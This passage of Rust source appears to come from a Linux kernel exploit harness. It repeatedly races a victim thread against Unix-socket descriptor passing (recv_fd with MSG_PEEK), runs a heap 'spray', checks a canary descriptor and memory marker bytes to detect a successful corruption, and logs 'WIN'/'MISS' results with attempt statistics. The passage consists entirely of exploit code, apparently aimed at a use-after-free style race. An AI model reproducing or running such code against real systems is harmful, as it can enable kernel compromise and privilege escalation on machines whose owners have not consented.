            while !victim.done.load(Ordering::Acquire) && mono_ns() < t_done_wait {
                std::hint::spin_loop();
            }
            if !victim.done.load(Ordering::Acquire) {
                stuck += 1;
            }
            if direct {
                if let Some(sp) = &spray {
                    sp.on.store(false, Ordering::Release);
                }
                busywait_ns(100_000);
                if canary_empty(canary) {
                    win = true;
                    stage = 9;
                }
            }

            let vcount = victim.count.load(Ordering::Acquire);
            let verr = victim.err_v.load(Ordering::Acquire);
            let vdur = victim.dur_ns.load(Ordering::Acquire);
            let ts = victim.t_start.load(Ordering::Acquire);
            let te = victim.t_end.load(Ordering::Acquire);

            if arm && (log_all || direct || win || tries <= 4 || tries % 25 == 0 || vcount >= 0) {
                let sc = map.scan_cold();
                let w = map.warm_snapshot();
                let w47 = w.iter().filter(|&&x| x == 0x47).count();
                let w42 = w.iter().filter(|&&x| x == 0x42).count();
                if sc.c47 > 0 || sc.other > 0 || w47 > 0 {
                    marked += 1;
                }
                println!(
                    "[ringseg] {} stage={stage} try={tries} f0={f0} f1={f1} wait_us={wait_us_done} vcount={vcount} verr={verr} vdur_us={} t0={ts} t1={te} c42={} c47={} other={} first_non42={} last_non42={} warm42={w42} warm47={w47}",
                    if win { "WIN(arm)" } else { "MISS(arm)" },
                    vdur / 1000,
                    sc.c42,
                    sc.c47,
                    sc.other,
                    sc.first_non42,
                    sc.last_non42
                );
            } else if win {
                println!(
                    "[ringseg] WIN({}) stage={stage} try={tries} f0={f0} f1={f1} wait_us={wait_us_done} vcount={vcount} verr={verr} vdur_us={} t0={ts} t1={te}",
                    if arm { "arm" } else { "stop" },
                    vdur / 1000
                );
            } else if vcount < 0 && vdur < 1000 {
                // peek found nothing (queue already collected before V ran)
                stuck += 0;
            }

            if win {
                unsafe {
                    close(a_dup);
                    close(canary);
                }
                break;
            }
            let rec = recv_fd(a_dup, MSG_PEEK | MSG_DONTWAIT);
            unsafe {
                close(a_dup);
                close(canary);
            }
            if rec >= 0 {
                b = rec;
                continue;
            }
            break;
        }
        map.clear_gate();
        unsafe {
            close(g.a_send);
            close(g.barrier[0]);
            close(g.barrier[1]);
        }
        if tries % 100 == 0 {
            println!(
                "[ringseg] progress tries={tries} wins={wins} gates={gates} marked={marked} stuck={stuck}"
            );
        }
    }

    println!(
        "[ringseg] n={n} k={k} close={close_delay} res={resurrect} wins={wins} tries={tries} gates={gates} marked={marked} stuck={stuck}"
    );
}
